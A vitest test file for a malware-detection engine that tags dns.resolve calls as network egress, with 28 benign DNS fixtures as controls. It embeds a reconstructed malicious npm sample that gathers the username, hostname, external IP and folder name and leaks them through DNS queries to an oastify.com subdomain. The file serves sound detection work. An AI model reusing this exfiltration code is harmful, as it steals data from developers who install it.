/**
 * M1.4-A: DNS Egress Observation (H-DNS-1).
 * Capture dns.resolve/resolve* as egress network evidence; dns.lookup as
 * non-egress DNS observation. Observation-only: must NOT flip verdicts.
 *
 * Gate:
 *   +1 DNS observation on 000webhost-admin with provenance
 *   Determinism: identical output across runs
 *   0 induced FP/FN verdict changes (M0 + H6a unchanged)
 *   25+ benign DNS-heavy fixtures: 0 induced FP
 *
 * Scope: NO claim about 0x-smart-contracts, 7702-eoa, or H6a promotion.
 */
import { describe, it, expect } from 'vitest';
import { createRequire } from 'node:module';

const req = createRequire(import.meta.url);
/* eslint-disable @typescript-eslint/no-explicit-any */
const driver: any = req('../../core/engine/sentinel_x/driver.js');
const { extractFile }: any = req('../../core/engine/sentinel_x/evidenceFeed.js');

function dnsObs(src: string): any {
  return extractFile('test.js', src).observations.filter((o: any) => o.kind === 'network_dns');
}

function h6(out: any): any {
  return out.hypothesisResults.find((h: { hypothesis: string }) => h.hypothesis === 'H6a');
}

// 000webhost-admin (reconstructed from frozen corpus — no encoding artifacts)
const MALICIOUS_CODE = `
const os = require('os');
const dns = require('dns');
const https = require('https');
const path = require('path');
const user = os.userInfo().username;
const hostname = os.hostname();
const projectFolderName = path.basename(__dirname);
const getExternalIP = () => new Promise((resolve, reject) => {
  https.get('https://api.ipify.org?format=json', (res) => {
    let data = '';
    res.on('data', (chunk) => { data += chunk; });
    res.on('end', () => { try { resolve(JSON.parse(data).ip); } catch (e) { reject('err'); } });
  }).on('error', () => reject('no ip'));
});
const sanitizeForDNS = (input) => input.replace(/[^a-zA-Z0-9.-]/g, '_');
const sendDNSData = async () => {
  const externalIP = await getExternalIP();
  const data = \`\${sanitizeForDNS(user)}-\${sanitizeForDNS(hostname)}-\${sanitizeForDNS(externalIP)}-\${sanitizeForDNS(projectFolderName)}\`;
  const domain = \`\${data}.kc0262r8oypagq3e8f89uaqmodu4i16q.oastify.com\`;
  dns.resolve(domain, (err, addresses) => { if (err) console.error(err); });
};
sendDNSData();
`.trim();

// 28 benign DNS-heavy fixtures: legitimate use-cases across resolve/lookup families
const BENIGN: Array<{ name: string; code: string; egress: boolean }> = [
  { name: 'resolve-static', code: 'const dns=require("dns"); dns.resolve("example.com",()=>{});', egress: true },
  { name: 'resolve4-static', code: 'const dns=require("dns"); dns.resolve4("1.1.1.1",()=>{});', egress: true },
  { name: 'resolve6-static', code: 'const dns=require("dns"); dns.resolve6("::1",()=>{});', egress: true },
  { name: 'resolveCname', code: 'const dns=require("dns"); dns.resolveCname("alias.example.com",()=>{});', egress: true },
  { name: 'resolveMx', code: 'const dns=require("dns"); dns.resolveMx("gmail.com",()=>{});', egress: true },
  { name: 'resolveSrv', code: 'const dns=require("dns"); dns.resolveSrv("_sip._tcp.example.com",()=>{});', egress: true },
  { name: 'resolveTxt', code: 'const dns=require("dns"); dns.resolveTxt("example.com",()=>{});', egress: true },
  { name: 'resolveSoa', code: 'const dns=require("dns"); dns.resolveSoa("example.com",()=>{});', egress: true },
  { name: 'resolveNs', code: 'const dns=require("dns"); dns.resolveNs("example.com",()=>{});', egress: true },
  { name: 'resolvePtr', code: 'const dns=require("dns"); dns.resolvePtr("8.8.8.8",()=>{});', egress: true },
  { name: 'resolveNaptr', code: 'const dns=require("dns"); dns.resolveNaptr("example.com",()=>{});', egress: true },
  { name: 'resolveAny', code: 'const dns=require("dns"); dns.resolveAny("example.com",()=>{});', egress: true },
  { name: 'promises-resolve', code: 'const dns=require("dns"); dns.promises.resolve("example.com").catch(()=>{});', egress: true },
  { name: 'promises-resolveMx', code: 'const dns=require("dns"); dns.promises.resolveMx("gmail.com").catch(()=>{});', egress: true },
  { name: 'promises-resolveAny', code: 'const dns=require("dns"); dns.promises.resolveAny("example.com").catch(()=>{});', egress: true },
  { name: 'lookup-ipv4', code: 'const dns=require("dns"); dns.lookup("example.com",()=>{});', egress: false },
  { name: 'lookup-service', code: 'const dns=require("dns"); dns.lookupService("127.0.0.1",80,()=>{});', egress: false },
  { name: 'promises-lookup', code: 'const dns=require("dns"); dns.promises.lookup("example.com").catch(()=>{});', egress: false },
  { name: 'promises-lookupService', code: 'const dns=require("dns"); dns.promises.lookupService("10.0.0.1",443).catch(()=>{});', egress: false },
  { name: 'health-check-resolve', code: 'const dns=require("dns"); dns.resolve("health.internal",()=>{});', egress: true },
  { name: 'mx-check', code: 'const dns=require("dns"); dns.resolveMx("mail.company.com",()=>{});', egress: true },
  { name: 'srv-ldap', code: 'const dns=require("dns"); dns.resolveSrv("_ldap._tcp.corp.com",()=>{});', egress: true },
  { name: 'txt-spf', code: 'const dns=require("dns"); dns.resolveTxt("domain.com",()=>{});', egress: true },
  { name: 'const-host-resolve', code: 'const dns=require("dns"); const host="api.company.io"; dns.resolve4(host,()=>{});', egress: true },
  { name: 'const-host-lookup', code: 'const dns=require("dns"); const h="svc.internal"; dns.lookup(h,()=>{});', egress: false },
  { name: 'dual-resolve', code: 'const dns=require("dns"); dns.resolve("a.com",()=>{}); dns.resolve("b.com",()=>{});', egress: true },
  { name: 'resolve-then-log', code: 'const dns=require("dns"); dns.resolve("target.io",(e,a)=>{ console.log(a); });', egress: true },
  { name: 'nested-lookup', code: 'function check(d){ const dns=require("dns"); dns.lookup(d,()=>{}); }', egress: false },
];

describe('M1.4-A DNS Egress Observation (H-DNS-1)', () => {

  // --- unit: extractFile ---

  it('static string literal -> resolve egress', () => {
    const obs = dnsObs('const dns=require("dns"); dns.resolve("example.com",()=>{});');
    expect(obs).toHaveLength(1);
    expect(obs[0]).toMatchObject({ operation: 'resolve', egress: true, host: 'example.com', hostDynamic: false });
  });

  it('resolve4 static literal', () => {
    const obs = dnsObs('const dns=require("dns"); dns.resolve4("1.1.1.1",()=>{});');
    expect(obs[0].operation).toBe('resolve');
    expect(obs[0].host).toBe('1.1.1.1');
  });

  it('template literal preserves static suffix in host schema', () => {
    const code = 'const dns=require("dns"); const d="x"; dns.resolve(`${d}.oastify.com`,()=>{});';
    const obs = dnsObs(code);
    expect(obs).toHaveLength(1);
    expect(obs[0].host).toBe('<dyn>.oastify.com');
    expect(obs[0].hostDynamic).toBe(true);
  });

  it('dns.promises.resolve captured with api field', () => {
    const obs = dnsObs('const dns=require("dns"); dns.promises.resolve("a.com").catch(()=>{});');
    expect(obs[0]).toMatchObject({ operation: 'resolve', api: 'dns.promises.resolve' });
  });

  it('dns.lookup -> operation lookup, egress false', () => {
    const obs = dnsObs('const dns=require("dns"); dns.lookup("example.com",()=>{});');
    expect(obs[0]).toMatchObject({ operation: 'lookup', egress: false });
  });

  it('dns.lookupService -> operation lookup, egress false', () => {
    const obs = dnsObs('const dns=require("dns"); dns.lookupService("127.0.0.1",80,()=>{});');
    expect(obs[0]).toMatchObject({ operation: 'lookup', egress: false });
  });

  it('require("dns") alone -> no network_dns observation', () => {
    expect(dnsObs('const dns=require("dns");')).toHaveLength(0);
  });

  it('non-dns member expressions not captured', () => {
    expect(dnsObs('const pkg=require("pkg"); pkg.resolve("x",()=>{});')).toHaveLength(0);
    expect(dnsObs('obj.lookup("x",()=>{});')).toHaveLength(0);
    expect(dnsObs('app.resolve("x");')).toHaveLength(0);
  });

  it('const-propagated identifier resolves to literal', () => {
    const code = 'const dns=require("dns"); const host="svc.internal"; dns.resolve(host,()=>{});';
    const obs = dnsObs(code);
    expect(obs[0].host).toBe('svc.internal');
    expect(obs[0].hostDynamic).toBe(false);
  });

  it('unresolved identifier -> host <dyn>', () => {
    const obs = dnsObs('const dns=require("dns"); dns.resolve(unknownVar,()=>{});');
    expect(obs[0].host).toBe('<dyn>');
    expect(obs[0].hostDynamic).toBe(true);
  });

  it('binary + fold in host schema', () => {
    const obs = dnsObs('const dns=require("dns"); dns.resolve("api"+"."+".com",()=>{});');
    expect(obs[0].host).toBe('api..com');
    expect(obs[0].hostDynamic).toBe(false);
  });

  it('call expression in host -> host <call:...>', () => {
    const code = 'const dns=require("dns"); const sanitize=(x)=>x; dns.resolve(sanitize("a.com"),()=>{});';
    const obs = dnsObs(code);
    expect(obs[0].host).toMatch(/^<call:/);
    expect(obs[0].hostDynamic).toBe(true);
  });

  it('determinism: two extractions produce identical network_dns observations', () => {
    const code = 'const dns=require("dns"); const x="q"; dns.resolve(`${x}.test.io`,()=>{}); dns.lookup("y.io",()=>{});';
    const a = extractFile('det.js', code);
    const b = extractFile('det.js', code);
    const na = a.observations.filter((o: any) => o.kind === 'network_dns');
    const nb = b.observations.filter((o: any) => o.kind === 'network_dns');
    expect(na).toEqual(nb);
    expect(na).toHaveLength(2);
  });

  // --- integration: target (000webhost-admin) ---

  it('000webhost-admin: DNS observation with oastify.com provenance + H6a NOT_ENTAILED', () => {
    const out = driver.analyze({ id: 'target-000webhost', files: [{ name: 'index.js', content: MALICIOUS_CODE }] });
    const obs = out.observations.filter((o: any) => o.kind === 'network_dns');
    expect(obs.length).toBeGreaterThanOrEqual(1);
    const resolveObs = obs.find((o: any) => o.operation === 'resolve');
    expect(resolveObs).toBeDefined();
    expect(resolveObs.host).toContain('.oastify.com');
    expect(resolveObs.hostDynamic).toBe(true);
    expect(resolveObs.egress).toBe(true);
    // verdict unchanged: observation must NOT flip H6a
    expect(h6(out).verdict).toBe('NOT_ENTAILED');
  });

  // --- 28 benign DNS-heavy controls: 0 induced FP ---

  describe('benign DNS controls (28 fixtures, 0 induced FP)', () => {
    for (const fx of BENIGN) {
      it(`${fx.name}: H6a NOT_ENTAILED + egress=${fx.egress}`, () => {
        const out = driver.analyze({
          id: `benign-${fx.name}`,
          files: [{ name: 'dns-check.js', content: fx.code }],
        });
        const h = h6(out);
        expect(h).toBeDefined();
        expect(h.verdict).toBe('NOT_ENTAILED');
        const obs = out.observations.filter((o: any) => o.kind === 'network_dns');
        expect(obs.length).toBeGreaterThanOrEqual(1);
        for (const o of obs) {
          expect(o.egress).toBe(fx.egress);
        }
      });
    }
  });
});
